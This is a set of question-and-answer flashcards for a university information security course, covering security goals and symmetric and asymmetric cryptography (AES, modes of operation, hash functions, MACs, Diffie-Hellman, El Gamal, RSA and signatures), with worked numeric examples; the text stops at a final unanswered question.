# SFL Karteikarten

`[+]` = not stated on the slide (added explanation or correction). Notation: `⊕` = XOR, `|` = concatenation.

---

# 01 Introduction

**Q1:** What are the three information security goals of the CIA triad?
**A1:** Confidentiality, Integrity, Availability.

**Q2:** Define confidentiality.
**A2:** An untrusted party cannot see, learn, leak or infer sensitive (private) data.

**Q3:** Define integrity.
**A3:** Data and/or systems can only be altered in an intended and authorized manner.

**Q4:** Define availability.
**A4:** Data and services are accessible by their designated users.

**Q5:** Name four additional security goals beyond the CIA triad.
**A5:** Authenticity, non-repudiation, accountability, anonymity. (The list is not exhaustive.)

**Q6:** Define authenticity and give an example.
**A6:** The property of being genuine and being able to be verified and trusted. Example: a user logs in with username/password.

**Q7:** Define non-repudiation and give an example.
**A7:** An entity cannot dispute that it took a certain action. Example: a signed document or email.

**Q8:** How does non-repudiation relate to authenticity?
**A8:** It extends authenticity: the proof is also verifiable by a third party.

**Q9:** Define accountability and give an example.
**A9:** The ability to trace actions back to an identity. Example: a library can record which users read an eBook.

**Q10:** Define anonymity and give an example.
**A10:** The ability to remain unidentified. Example: giving anonymous feedback using the Tor browser.

**Q11:** Which two of the additional security goals conflict with each other, and why?
**A11:** Accountability and anonymity: one requires tracing actions to an identity, the other requires remaining unidentified.

---

# 02 Symmetric Cryptography

### Temeller

**Q1:** What is cryptography?
**A1:** The study of techniques that allow secure communication in the presence of attackers.

**Q2:** Compare symmetric and asymmetric cryptography (keys, distribution, speed).
**A2:** Symmetric: the same key encrypts and decrypts; it must be shared between the partners; usually fast. Asymmetric: key pair (public key encrypts, private key decrypts); the public key can be given to everyone, so distribution is easy; usually slow.

**Q3:** How does the Caesar cipher work?
**A3:** Each character is rotated in the alphabet by the secret key k. Encrypt: add k. Decrypt: subtract k.

**Q4:** Why is the Caesar cipher insecure?
**A4:** The key strength is only log2(25) ≈ 5 bits, and statistical analysis can reveal likely character mappings.

**Q5:** How large was Enigma's key space, and why was brute force not even needed?
**A5:** About 47 bits (150,738,274,937,250 configurations). Enigma had structural weaknesses.

**Q6:** State Kerckhoffs's principle.
**A6:** The design of a cryptographic system should not require secrecy, and compromise of the system should not inconvenience the correspondents. `[+]` In short: only the key must be secret.

**Q7:** Give three reasons why security through algorithm obscurity fails.
**A7:** (1) A key is easier to hide than an algorithm. (2) A key is easier to change than an algorithm. (3) Communication is easier if everyone shares the same algorithm.

**Q8:** Why are publicly scrutinized designs more trustworthy?
**A8:** Their weaknesses get found over time.

**Q9:** How many keys of length n bits exist, and how does brute-force effort grow?
**A9:** 2^n keys. The effort grows exponentially in the key length.

**Q10:** What should be the most efficient way to break a good cryptosystem?
**A10:** Enumerating all possible keys. There should be no more efficient way.

**Q11:** Session key vs. long-term key?
**A11:** A session key is used for a single session and then discarded. A long-term key is used for all future communication.

### One Time Pad

**Q12:** Give the encryption and decryption formulas of the One Time Pad.
**A12:** c = m ⊕ k and m = c ⊕ k, with m and k both n bits long.

**Q13:** Under which condition is the OTP provably secure, and what does the ciphertext still reveal?
**A13:** If and only if the key is used once. It reveals only the message length (if no padding is used).

**Q14:** Why does brute-forcing an OTP not help?
**A14:** Trying all keys generates all possible plaintexts, so the attacker cannot tell which one is correct.

**Q15:** What happens if an OTP key is used twice? Show the formula.
**A15:** c1 ⊕ c2 = m1 ⊕ k ⊕ m2 ⊕ k = m1 ⊕ m2. The key cancels out and the XOR of the plaintexts leaks.

**Q16:** Name the two disadvantages of the OTP.
**A16:** (1) It is secret for exactly one message only. (2) The key must be at least as long as the message, so key generation and sharing are impractical.

### Block ciphers & PRP

**Q17:** Name the six goals for a symmetric cryptosystem.
**A17:** (1) Arbitrary input lengths. (2) Keys can be much shorter than messages (|k| ≪ |m|). (3) Key reuse for multiple messages. (4) Ciphertext not (much) longer than plaintext. (5) Efficient decryption. (6) Plaintext patterns not visible in the ciphertext.

**Q18:** What is a block cipher?
**A18:** It encrypts fixed-length blocks. The message is split into m1, ..., mn; F_k(m) encrypts and its inverse F_k^-1(c) decrypts.

**Q19:** What is a pseudorandom permutation (PRP)? Name its two conditions.
**A19:** A deterministic function F_k(m) with a random key k and a message of length n. Permutation: it is a bijection from a set to itself, so the output is also exactly n bits. Pseudorandomness: for a random k, the output is indistinguishable from random for every efficient algorithm that cannot guess the key.

**Q20:** Name two constructions believed to be PRPs.
**A20:** Blowfish and AES.

### AES

**Q21:** What kind of cipher is AES, and what are its block size, key sizes and round counts?
**A21:** A substitution-permutation network (a.k.a. Rijndael) designed to behave like a PRP. Block: 128 bits (16 B). Keys: 128, 192 or 256 bits. Rounds: 10 (AES-128) to 14 (AES-256).

**Q22:** Name the four primitives of an AES round in order.
**A22:** 1. SubBytes, 2. ShiftRows, 3. MixColumns, 4. AddRoundKey.

**Q23:** What does SubBytes do?
**A23:** It substitutes each byte (octet) using a fixed S-box (substitution box).

**Q24:** What does ShiftRows do?
**A24:** It shifts the bytes in row i of the 4x4 matrix by i positions to the left, with wrapping (row 0 stays unchanged).

**Q25:** In what order are the 16 bytes of a block placed in the AES matrix?
**A25:** Column by column: B0,0, B1,0, B2,0, B3,0, B0,1, B1,1, ..., B3,3.

**Q26:** What does MixColumns do?
**A26:** It multiplies each column with a constant matrix (rows: 02 03 01 01 / 01 02 03 01 / 01 01 02 03 / 03 01 01 02).

**Q27:** What does AddRoundKey do?
**A27:** It XORs the current block state with the round key derived from k.

**Q28:** What does the AES key schedule do, and how many round keys does AES-128 need?
**A28:** It expands k into separate round keys. AES-128 needs 10 + 1 = 11: k0 to k10.

**Q29:** Give the three cases of the AES-128 key schedule formula (N = 4).
**A29:** i < N: W_i = K_i. i ≥ N and i ≡ 0 (mod N): W_i = W_(i-N) ⊕ SubW(RotW(W_(i-1))) ⊕ Rcon_(i/N). Otherwise: W_i = W_(i-N) ⊕ W_(i-1).

**Q30:** What are RotW, SubW and Rcon in the AES key schedule?
**A30:** RotW rotates the 4 bytes of a word one byte to the left. SubW substitutes each of the 4 bytes using the S-box. Rcon_i is a round constant (0x01, 0x02, 0x04, 0x08, ...).

**Q31:** Why not use the same key k in every AES round?
**A31:** Identical round keys make the rounds self-similar, which allows slide attacks.

**Q32:** What is the purpose of the round constant Rcon?
**A32:** It makes every round key different, even for a key like 0...0.

**Q33:** Why would AES with only AddRoundKey be insecure?
**A33:** It would be an OTP with a reused key: m1 ⊕ k_i ⊕ m2 ⊕ k_i = m1 ⊕ m2.

**Q34:** Define confusion and diffusion.
**A34:** Confusion: hide the relation to the key. Diffusion: spread each bit over all others.

### Modes of operation

**Q35:** What is a mode of operation, and why does it matter?
**A35:** It describes how to encrypt messages of arbitrary length by combining blocks. A poorly designed mode can leak content even if the underlying block cipher is secure.

**Q36:** How does ECB work?
**A36:** Each block is encrypted separately and independently with the same key: c_i = F_k(m_i).

**Q37:** Name the two drawbacks of ECB.
**A37:** (1) Equal plaintext blocks give equal ciphertext blocks, so patterns leak. (2) Modifying one ciphertext block only affects the corresponding plaintext block; all others stay untouched.

**Q38:** What does the "ECB penguin" demonstrate?
**A38:** An image encrypted with ECB is still recognizable: ECB leaks plaintext patterns, even with a strong PRP.

**Q39:** Give the CBC encryption and decryption formulas.
**A39:** Encryption: c_i = F_k(m_i ⊕ c_(i-1)) with c_0 = IV. Decryption: m_i = c_(i-1) ⊕ F_k^-1(c_i).

**Q40:** What is the IV in CBC, and which properties must it have?
**A40:** A random XOR pad for the first block. It does not need to be secret, but it must not be predictable (otherwise: BEAST attack).

**Q41:** Name the advantages of CBC over ECB.
**A41:** Identical plaintext blocks do not give identical ciphertext blocks (not even the first one, thanks to the random IV), and similar plaintext patterns result in different ciphertexts.

**Q42:** CBC: what does a bit flip in plaintext block m_x change during encryption?
**A42:** The ciphertext blocks c_x to c_n, i.e., this block and all following ones.

**Q43:** CBC: what does a bit flip in ciphertext block c_x change during decryption?
**A43:** It invalidates m_x completely and flips the bit at the same position in m_(x+1), due to the XOR.

**Q44:** Why can CBC be decrypted in parallel but not encrypted in parallel?
**A44:** Fewer data dependencies in decryption: `[+]` it only needs c_i and c_(i-1), which are all known already. Encryption of block i must wait for the result c_(i-1).

**Q45:** Quiz: could you implement the Caesar cipher in CBC mode, and would it be more secure?
**A45:** Yes, but it is similarly weak. `[+]` The IV and ciphertext blocks are public, so the attacker can undo the chaining and still only has to try the tiny key space.

**Q46:** How does CTR mode work? Give the formulas.
**A46:** A per-message IV is concatenated with a block-unique counter and fed into F_k; the output encrypts the block like an OTP. Enc: c_i = F_k(IV|CTR_i) ⊕ m_i. Dec: m_i = c_i ⊕ F_k(IV|CTR_i).

**Q47:** What must hold for the counter sequence in CTR mode, and why?
**A47:** It may be public and arbitrary but must never repeat across messages under the same key. `[+]` Otherwise the same pad is reused, as with OTP reuse. In practice it starts at 0 and increments by one per block.

**Q48:** Name the benefits of CTR mode.
**A48:** Encryption and decryption are parallelizable, and random read is possible.

**Q49:** What does "malleable ciphertext" mean?
**A49:** An attacker without the key can make controlled changes to the ciphertext that turn into changes of the plaintext after decryption. Encryption with ECB, CBC or CTR alone gives no integrity.

### Hash functions

**Q50:** What is a cryptographic hash function? Name its three conditions.
**A50:** A deterministic function H(m) for messages of any length with: compression (fixed-length output), collision resistance, and preimage resistance (one-way function).

**Q51:** Define collision resistance and give the ideal number of attempts (n-bit hash).
**A51:** It is hard to find any m and m' ≠ m with h(m) = h(m'). Ideally 2^(n/2) attempts.

**Q52:** Define preimage resistance and give the ideal number of attempts (n-bit hash).
**A52:** Given h(m), it is hard to find m. Ideally 2^n attempts.

**Q53:** Define second preimage resistance and give the ideal number of attempts (n-bit hash).
**A53:** Given m and h(m), it is hard to find m' ≠ m with h(m) = h(m'). Ideally 2^n attempts.

**Q54:** What is the difference between collision resistance and second preimage resistance?
**A54:** Collision resistance: the attacker may choose both inputs freely. Second preimage resistance: one concrete input m is given and a colliding one must be found.

**Q55:** What is the birthday paradox?
**A55:** With only 23 people in a room, the chance that two share a birthday is over 50% (365 possible outputs).

**Q56:** Explain the reasoning behind the birthday paradox.
**A56:** The chance for a single pair is low, but the number of pairs n(n-1)/2 grows quadratically with n, and the number of pairs dominates the chance of a collision.

**Q57:** What does the birthday paradox imply for hash functions?
**A57:** Compression must not be too aggressive: for an n-bit digest, about 2^(n/2) messages are enough to find a collision.

**Q58:** Quiz: which of the three hash conditions does H'(m) → 0 fulfill?
**A58:** Compression and one-wayness, but not collision resistance. `[+]` The output 0 reveals nothing about m, but every pair of inputs collides.

**Q59:** What is the security status of MD5, SHA-1, SHA-2 and SHA-3?
**A59:** MD5: broken, collisions can be found efficiently. SHA-1: (partially) broken, collisions in ~100 GPU years. SHA-2 (by the NSA, e.g., SHA-256) and SHA-3 (Keccak, by Bertoni, Daemen, Peeters, van Assche): the better choices.

### SHA-1 & Merkle-Damgård

**Q60:** How does SHA-1 prepare its input?
**A60:** Pad with one "1" bit and then at least 64 "0" bits to a multiple of 512 bits, store the original length in the final 64 bits of the padding, and split into 512-bit blocks.

**Q61:** How does SHA-1's block expansion work?
**A61:** The 512-bit block is divided into 16 words of 4 B (W_0 to W_15). 64 more words are generated: W_t = (W_(t-3) ⊕ W_(t-8) ⊕ W_(t-14) ⊕ W_(t-16)) << 1. Result: 80 words (5x 512 bits).

**Q62:** Describe one of the 80 steps of the SHA-1 compression function.
**A62:** A_tmp = E + (A << 5) + W_t + K_t + f(t, B, C, D); then E = D; D = C; C = B << 30; B = A; A = A_tmp. A to E are initialized with well-defined constants.

**Q63:** Give SHA-1's function f for the different step ranges.
**A63:** t = 0-19: (B&C) | (¬B&D). t = 20-39 and 60-79: B ⊕ C ⊕ D. t = 40-59: (B&C) | (B&D) | (C&D).

**Q64:** Give SHA-1's constants K_t.
**A64:** 2^30·√2 (t = 0-19), 2^30·√3 (20-39), 2^30·√5 (40-59), 2^30·√10 (60-79).

**Q65:** Explain the Merkle-Damgård construction.
**A65:** It builds a collision-resistant hash from a collision-resistant one-way compression function C. The message is split into M_1 ... M_n; starting from an IV, C is applied block by block to the previous state and M_i; a final transformation g gives the digest H(m). SHA-1 follows it.

### MAC & integrity

**Q66:** What does a Message Authentication Code (MAC) guarantee?
**A66:** Integrity: based on a secret key, the receiver can detect whether the message was tampered with on its way from the sender.

**Q67:** How does CBC-MAC compute the tag?
**A67:** The sender encrypts m using CBC with the tagging key tk and uses the last encrypted block c_n as tag t.

**Q68:** How does the recipient validate a CBC-MAC tag?
**A68:** Decrypt c' with k and re-encrypt with tk: F_tk(F_k^-1(c')), which gives t' = c'_n. If and only if t' = t, the ciphertext was not manipulated.

**Q69:** Name the three pitfalls of CBC-MAC.
**A69:** (1) Never use the same key for encryption (k) and tagging (tk). (2) No predictable IVs (otherwise: replay attacks). (3) Messages must have a fixed size (otherwise: extension attacks).

**Q70:** What is the performance drawback of CBC-MAC according to the lecture?
**A70:** CBC-MAC on full messages becomes unnecessarily slow. `[+]` Because k ≠ tk, the whole message goes through the block cipher twice.

**Q71:** What is a secret prefix MAC, and what is it vulnerable to?
**A71:** t = H(k|m). With Merkle-Damgård hashes it is vulnerable to length extension attacks.

**Q72:** Length extension attack: what does the attacker know, and what is the goal?
**A72:** Known: H(k|m), m and len(k), but not k. Goal: compute a valid tag for m* = m|m' without knowing or guessing k.

**Q73:** How does a length extension attack work?
**A73:** The attacker derives the hash's inner state (e.g., A-E in SHA-1) from the digest H(k|m) and resumes the computation with the appended blocks. This works for any number of added blocks; the deterministic padding has to be taken into account.

**Q74:** What is a secret suffix MAC? Name its advantage and its drawback.
**A74:** t = H(m|k). Advantage: no extension possible, as the key is at the end. Drawback: broken if the hash is not collision-resistant (e.g., MD5, SHA-1).

**Q75:** Give the HMAC formula and explain k', ipad and opad.
**A75:** t = H((k' ⊕ opad) | H((k' ⊕ ipad) | m)). k' is k padded with zero bytes to the block size of the hash. opad = 0x5c...5c and ipad = 0x36...36 are constant outer and inner pads.

**Q76:** Why is HMAC better than simple keyed hashes?
**A76:** It was proven secure, and it is to some extent resistant against collisions in the underlying hash function.

### Authenticated encryption & outlook

**Q77:** What is the difference between AE and AEAD?
**A77:** AE (authenticated encryption) guarantees confidentiality and integrity. AEAD additionally provides integrity for non-encrypted "associated data".

**Q78:** How does Galois/Counter Mode (GCM) work?
**A78:** It extends CTR mode: an authentication tag (which also covers the IV) is computed during encryption by multiplying the previous tag with a constant H in a finite space.

**Q79:** Name the advantages of GCM.
**A79:** It authenticates "on the fly" during encryption and decryption, and both are easy to parallelize.

**Q80:** Which two challenges remain open with symmetric cryptography?
**A80:** (1) Every pair of communication parties needs its own secret key, and there is no way to securely derive one using symmetric crypto alone. (2) HMAC cannot differentiate who tagged a message, the sender or the recipient.

---

# 03 Asymmetric Cryptography

### Motivation & key exchange

**Q1:** How many symmetric keys do n users need to communicate pairwise?
**A1:** n(n-1)/2, one secret key per communication pair.

**Q2:** Which two problems of symmetric crypto does asymmetric crypto address?
**A2:** (1) Securely exchanging symmetric keys over an untrusted channel (key exchange). (2) Removing the need to compute and store n(n-1)/2 symmetric keys (public-key confidentiality and integrity).

**Q3:** What is the general idea of a key exchange, and what can the attacker do?
**A3:** Derive a secret key from publicly exchanged information over an insecure channel. Attackers are assumed to eavesdrop, manipulate, withhold and replay communication.

**Q4:** Why not simply exchange keys out-of-band or in plaintext?
**A4:** A secure out-of-band channel (e.g., phone) is infeasible in practice; sending keys in plaintext allows eavesdropping.

**Q5:** How does the straw-man password-based key derivation work?
**A5:** The server sends a nonce n; both sides compute k = {n}_pw (n encrypted under the shared password) and encrypt their data with k.

**Q6:** Why is the password-based key derivation insecure?
**A6:** The key depends only on the password, which has too little entropy and can be brute-forced. Once pw and n are known, so is the key. In addition, an attacker can replay an old n to enforce the same old key.

### Merkle's Puzzle

**Q7:** Describe the four steps of Merkle's Puzzle.
**A7:** (1) Alice sends n puzzles p_i = {(I_i, S_i)}_Wi, each with an identifier I_i and a strong key S_i, encrypted under a unique weak key W_i. (2) Bob picks a random puzzle p_j and brute-forces W_j, obtaining I_j and S_j. (3) Bob sends I_j to Alice. (4) Both use S_j as the key.

**Q8:** Quiz: how does Bob know that he brute-forced the correct weak key?
**A8:** The correct plaintext contains a well-known constant value. `[+]` Decrypting with a wrong key does not fail, it just yields garbage.

**Q9:** Quiz: may Bob send the puzzle index j instead of, or in addition to, the identifier I_j?
**A9:** No! j must remain secret. `[+]` Otherwise the attacker knows which single puzzle to brute-force. I_j reveals nothing, since it is only visible inside the encrypted puzzle.

**Q10:** Compare the effort of Bob and the attacker in Merkle's Puzzle (N attempts per puzzle, n puzzles).
**A10:** Bob: O(N), he solves one puzzle. Attacker: O(N·n), solving 50% of the puzzles on average and all in the worst case.

**Q11:** Why is Merkle's Puzzle not sufficient in practice?
**A11:** The attacker's extra effort (factor n) is too small for sufficient security, and increasing n is costly because all puzzles have to be transferred.

### Math: modular arithmetic & groups

**Q12:** What does x mod n mean? Give an example.
**A12:** The remainder when dividing x by n. Example: 12 mod 10 = 2, also written 12 ≡ 2 (mod 10).

**Q13:** Give the modular rules for addition, multiplication and exponentiation.
**A13:** (a + b) mod n = ((a mod n) + (b mod n)) mod n, likewise for subtraction. (a · b) mod n = ((a mod n) · (b mod n)) mod n. (a^x)^y mod n = (a^x mod n)^y mod n = a^(xy) mod n.

**Q14:** What is the order of an element a in a finite group G?
**A14:** The smallest positive integer n such that a^n = 1, where 1 is the identity of G.

**Q15:** Compute the order of 3 in Z*_11.
**A15:** 3^1 = 3, 3^2 = 9, 3^3 = 5, 3^4 = 4, 3^5 = 1 (mod 11), so ord(3) = 5.

**Q16:** What are a cyclic group and a generator?
**A16:** G is cyclic iff there is an element g such that every element of G can be written as a power of g. This g is a generator; its order equals the group order: ord(g) = |G|.

**Q17:** Is 2 a generator of Z*_11? Is 3?
**A17:** 2 is: its powers are 2, 4, 8, 5, 10, 9, 7, 3, 6, 1, so ord(2) = 10 = |Z*_11|. 3 is not: ord(3) = 5, it only reaches 1, 3, 4, 5, 9.

### Diffie-Hellman key exchange (DHKE)

**Q18:** Describe the steps of DHKE.
**A18:** Public: base/generator g and large prime p. Alice picks a secret x and sends X = g^x mod p. Bob picks a secret y and sends Y = g^y mod p. Alice computes k = Y^x mod p, Bob computes k = X^y mod p.

**Q19:** Prove that both DHKE parties get the same key.
**A19:** Y^x = (g^y)^x = g^(yx) = g^(xy) = (g^x)^y = X^y (mod p).

**Q20:** Which DHKE values are public and which are secret?
**A20:** Public: g, p, X, Y. Secret: the exponents x and y, and the derived key k.

**Q21:** On which hard problem does DHKE security rely?
**A21:** The discrete logarithm: finding x such that g^x mod p = X. It is practically impossible for large numbers on classical computers. Hardness of Diffie-Hellman ≈ hardness of the discrete logarithm.

**Q22:** Why is modular exponentiation called a one-way function?
**A22:** Computing g^x mod p is cheap (square-and-multiply), but inverting it (discrete logarithm) is hard, unless someone finds a practical algorithm.

### Square-and-multiply

**Q23:** Why is naive exponentiation infeasible, and how does square-and-multiply improve it?
**A23:** Naively, x^n needs n-1 multiplications (e.g., 2^1024 - 1 for the exponent 2^1024). Square-and-multiply reduces the complexity from linear to logarithmic in the exponent.

**Q24:** How does the square-and-multiply algorithm work?
**A24:** Write the exponent in binary and process it from MSB to LSB. First 1: initialize with g. Every following 0: square. Every following 1: square and multiply by g. For modular exponentiation, reduce mod n after every step.

**Q25:** Compute g^26 with square-and-multiply.
**A25:** 26 = 11010 in binary. 1: g. 1 (S+M): g^3. 0 (S): g^6. 1 (S+M): g^13. 0 (S): g^26.

**Q26:** How many operations does square-and-multiply need for an exponent of L = log2(e) bits?
**A26:** About L squares and about L/2 multiplications (on average 50% of the bits are ones).

### Public-key encryption & inverses

**Q27:** How does public-key encryption work in general?
**A27:** Each partner creates a key pair. The sender encrypts with the recipient's public key: c = enc_Bpub(m). The recipient decrypts with their own private key: m = dec_Bpriv(c).

**Q28:** What is the advantage of public-key encryption over exchanging keys?
**A28:** No key exchange is needed for each pair of users, and it even works offline.

**Q29:** Why does asymmetric crypto need an operation that is not self-inverting?
**A29:** The public key is known to everyone. If it could also undo the encryption (like XOR with the same key), there would be no secrecy.

**Q30:** What is a trapdoor function?
**A30:** A function whose inverse exists but can only be computed with extra secret knowledge. Modular arithmetic with multiplicative inverses offers this.

**Q31:** What is the modular multiplicative inverse, and when does it exist?
**A31:** k^-1 with k · k^-1 mod p = 1. It exists iff k and p are relatively prime (no common factor except 1). Example mod 10: 3 and 7 are inverses; 2, 4, 5, 6, 8 have none.

**Q32:** What does the Euclidean algorithm compute, and on which idea is it based?
**A32:** The greatest common divisor. gcd(a, b) = gcd(a - b, b) for a > b > 0, applied repeatedly: gcd(a, b) = gcd(a - b·x, b) with x = ⌊a/b⌋.

**Q33:** Compute gcd(973, 301) with the Euclidean algorithm.
**A33:** gcd(973, 301) = gcd(301, 70) = gcd(70, 21) = gcd(21, 7) = 7.

**Q34:** What does the extended Euclidean algorithm (EEA) solve?
**A34:** It finds coefficients s and t with gcd(a, b) = a·s + b·t.

**Q35:** Give the EEA recurrences, initial values and stop condition.
**A35:** q_i = ⌊r_(i-2) / r_(i-1)⌋; r_i = r_(i-2) mod r_(i-1); s_i = s_(i-2) - q_i·s_(i-1); t_i = t_(i-2) - q_i·t_(i-1). Start: r_0 = max(a,b), r_1 = min(a,b), s_0 = 1, s_1 = 0, t_0 = 0, t_1 = 1. Stop when r_i = 0; the result is in the row before.

**Q36:** Run the EEA for gcd(973, 301).
**A36:** Rows (q, r, s, t): (-, 973, 1, 0), (-, 301, 0, 1), (3, 70, 1, -3), (4, 21, -4, 13), (3, 7, 13, -42). So 7 = 973·13 + 301·(-42).

**Q37:** How does the EEA yield the inverse of b mod p?
**A37:** If gcd(p, b) = s·p + t·b = 1, then t·b ≡ 1 (mod p), because s·p ≡ 0. So t is the inverse of b.

**Q38:** Compute the inverse of 3 mod 10 with the EEA.
**A38:** EEA(10, 3): q = 3, r = 1, s = 1, t = -3. So 3^-1 = -3 ≡ 7 (mod 10). Check: 3·7 = 21 ≡ 1.

### El Gamal encryption

**Q39:** How does the naive DHKE-based El Gamal encryption work?
**A39:** Both derive k via DHKE. Encrypt: c = m · k mod p. Decrypt: m = c · k^-1 mod p.

**Q40:** Why is the naive DHKE-based El Gamal scheme broken if k is reused?
**A40:** As with OTP reuse, the key cancels out: c1/c2 = (m1·Y^x)/(m2·Y^x) = m1/m2 mod p. A full DHKE for every message would fix this but is unnecessarily slow.

**Q41:** Describe textbook El Gamal encryption (Alice sends to Bob).
**A41:** Bob publishes Y = g^y mod p (with g, p). Alice picks a random x and computes k_E = g^x mod p and k_M = Y^x mod p. She sends c = m · k_M mod p together with k_E.

**Q42:** How does Bob decrypt an El Gamal ciphertext (c, k_E)?
**A42:** He computes k_M = k_E^y mod p, then its inverse k_M^-1 (EEA), and m = c · k_M^-1 mod p.

**Q43:** What are k_E and k_M in El Gamal, and what happens for the next message?
**A43:** k_E is the ephemeral public key, k_M the encryption (message) key. For every message Alice chooses a new x and thus a new k_E and k_M, without any extra communication from Bob.

**Q44:** El Gamal example: p = 29, g = 2, y = 12, x = 5, m = 26. Compute Y, k_E, k_M, c and decrypt.
**A44:** Y = 2^12 mod 29 = 7. k_E = 2^5 mod 29 = 3. k_M = 7^5 mod 29 = 16. c = 26·16 mod 29 = 10. Decryption: k_M = 3^12 mod 29 = 16, k_M^-1 = 20, m = 10·20 mod 29 = 26.

### Euler's totient function

**Q45:** When are two integers relatively prime (coprime)?
**A45:** Iff their gcd is 1.

**Q46:** What does Euler's totient function φ(u) determine? Give φ(6) and φ(5).
**A46:** How many numbers in [1, u) are relatively prime to u. φ(6) = 2 (1 and 5), φ(5) = 4 (1, 2, 3, 4).

**Q47:** What is φ(u) for a prime u, and φ(pq) for two primes p and q?
**A47:** φ(u) = u - 1. φ(pq) = φ(p)·φ(q) = (p-1)(q-1).

**Q48:** Give the formula for φ(u) from the prime factorization, and compute φ(240).
**A48:** For u = p1^e1 · ... · pn^en: φ(u) = ∏ (p_i^e_i - p_i^(e_i - 1)). 240 = 2^4·3·5, so φ(240) = (16-8)(3-1)(5-1) = 8·2·4 = 64.

**Q49:** When is φ(u) easy to compute and when is it infeasible?
**A49:** Easy if the factorization of u is known. Infeasible (without quantum computers) for large numbers otherwise.

### RSA

**Q50:** What are the public and private keys in RSA?
**A50:** Public: (e, n). Private: (d, n), where d is the multiplicative inverse of e mod φ(n) (not mod n!). n is the RSA modulus.

**Q51:** Give the RSA encryption and decryption formulas.
**A51:** c = m^e mod n (with m < n) and m = c^d mod n.

**Q52:** Describe the steps of RSA key generation.
**A52:** (1) Choose two large primes p, q; n = pq. (2) Compute z = φ(n) = (p-1)(q-1). (3) Choose e < z with gcd(e, z) = 1. (4) Compute d = e^-1 mod z with the EEA. (5) Discard z, p and q; leaking one of them reveals d.

**Q53:** What does Euler's theorem say?
**A53:** m^φ(n) ≡ 1 (mod n) when gcd(m, n) = 1.

**Q54:** Prove the correctness of RSA (for gcd(m, n) = 1).
**A54:** From e·d ≡ 1 (mod φ(n)) follows e·d = 1 + t·φ(n). So m^(ed) = m · (m^φ(n))^t ≡ m · 1^t = m (mod n) by Euler's theorem.

**Q55:** RSA example: n = 33, e = 3, m = 5. Find d, encrypt and decrypt.
**A55:** φ(33) = 2·10 = 20. d = 7, since 3·7 = 21 ≡ 1 (mod 20). c = 5^3 mod 33 = 26. m = 26^7 mod 33 = 5.

**Q56:** Quiz: can an attacker compute d from e and n?
**A56:** No, the attacker does not know the primes p and q, and thus not φ(n).

**Q57:** On which assumption does RSA security rely, and which key size is recommended?
**A57:** Factoring n into p and q is hard. At least 2048 bits are recommended; the largest factored RSA number had 896 bits (per the slides, as of Sep 2026).

**Q58:** What happens if p, q or φ(n) leaks in RSA?
**A58:** RSA is broken. Knowing p gives q = n/p. Knowing φ(n) gives d via EEA(φ(n), e), and also p and q via p + q = n + 1 - φ(n).

**Q59:** Name three weaknesses of textbook RSA.
**A59:** (1) Malleable: c' = c·2^e mod n decrypts to 2m. (2) Deterministic, so prone to chosen-plaintext attacks. (3) Susceptible to some chosen-ciphertext attacks, because m1^e · m2^e = (m1·m2)^e.

**Q60:** How does OAEP padding fix textbook RSA?
**A60:** The plaintext is padded with random bytes and masked before encryption; the recipient removes mask and padding after decryption. As a result, the same plaintext gives different ciphertexts, and RSA is no longer malleable.

### Hybrid encryption

**Q61:** Why not use public-key encryption for everything?
**A61:** It is several orders of magnitude less efficient than symmetric encryption.

**Q62:** What is hybrid encryption?
**A62:** Public-key crypto is used to exchange a symmetric key, which then encrypts the follow-up communication. It can be built from any two secure public-key and private-key schemes.

**Q63:** Give two examples of hybrid encryption.
**A63:** TLS: the handshake (typically signed DHKE) negotiates a symmetric session key. OpenPGP: the recipient's public key encrypts a symmetric session key that encrypts the email.

### Digital signatures

**Q64:** What do digital signatures guarantee?
**A64:** Integrity (message not tampered with), authenticity (sender is known and verifiable) and non-repudiation (signer cannot deny signing).

**Q65:** How do RSA signatures work?
**A65:** Alice signs with her private key: sig = H(m)^d mod n and sends (m, sig). Bob checks with Alice's public key whether H(m) = sig^e mod n. It fails if m or sig was modified.

**Q66:** Why is signing m directly (instead of H(m)) insecure in RSA?
**A66:** From s = m^d mod n an attacker can forge a valid signature s' = s^x for m' = m^x. Example: squaring the signed amount of a money transfer. This is not possible with a cryptographic hash.

**Q67:** Name three further reasons to sign the hash instead of the message.
**A67:** (1) Asymmetric crypto is slow, and the hash is short. (2) A large m does not fit into the modulus (m < n). (3) Anyone could recover m from the signature via m = s^e mod n, even if m itself is sent encrypted.

**Q68:** Digital signature vs. MAC: which two properties do only signatures offer?
**A68:** Public verifiability: everybody can verify with the public key, so integrity proofs are transferable. Non-repudiation: the signer cannot deny having signed.

**Q69:** Why is non-repudiation impossible with MACs?
**A69:** Both parties share the same secret key. Even a trusted judge who knows the key cannot tell which of the two created the tag.

### PITM & signed DHKE

**Q70:** What can a person-in-the-middle (PITM) do?
**A70:** Observe, drop, alter and insert messages.

**Q71:** How does the PITM attack against DHKE work?
**A71:** Mallory replaces X by X' = g^x' and Y by Y' = g^y' and thus performs two key exchanges: k_A = Y'^x with Alice and k_B = X'^y with Bob. She can read and relay everything; Alice and Bob do not notice.

**Q72:** Why is plain DHKE vulnerable to PITM?
**A72:** Alice and Bob do not authenticate each other. DHKE alone only protects against passive attackers.

**Q73:** How does signed DHKE work?
**A73:** (1) Alice sends X. (2) Bob sends B, Y and s_B = sign_Bpriv(A, B, X, Y). (3) Alice verifies s_B with B_pub and sends s_A = sign_Apriv(A, B, X, Y). (4) Bob verifies s_A with A_pub. (5) Both compute k = Y^x = X^y.

**Q74:** What is the role of the long-term key in signed DHKE?
**A74:** It only signs. It is never used to derive k.

### Combining encryption and signatures

**Q75:** What is the problem with naive sign-then-encrypt, enc_Bpub(m, sign_Apriv(m))?
**A75:** Surreptitious forwarding: Bob decrypts (m, s) and re-encrypts it for Charlie. The signature is valid, so Charlie believes Alice wrote m to him.

**Q76:** What is the problem with naive encrypt-then-sign, c = enc_Bpub(m) with sign_Apriv(c)?
**A76:** Mallory drops Alice's signature and signs c herself. Bob believes Mallory wrote m, although she cannot even read it.

**Q77:** How do you combine signatures and encryption correctly?
**A77:** Authenticate the identities in the signed data: sign_Apriv("from Alice", "to Bob", m).

### Outlook

**Q78:** Which three new problems does public-key crypto open, and what are the solutions?
**A78:** (1) Whose public key is it? (authenticity): certificates and certificate authorities (PKI). (2) What if a long-term key leaks later? (forward secrecy): session keys via DHKE, long-term key only for signing. (3) How to un-publish a key? (revocation): key lifetimes, CRLs/OCSP.

**Q79:** Why does public-key crypto alone not solve the PITM problem?
**A79:** It only moves the problem: the PITM now substitutes the public key instead of g^x.

**Q80:** What is forward secrecy about?
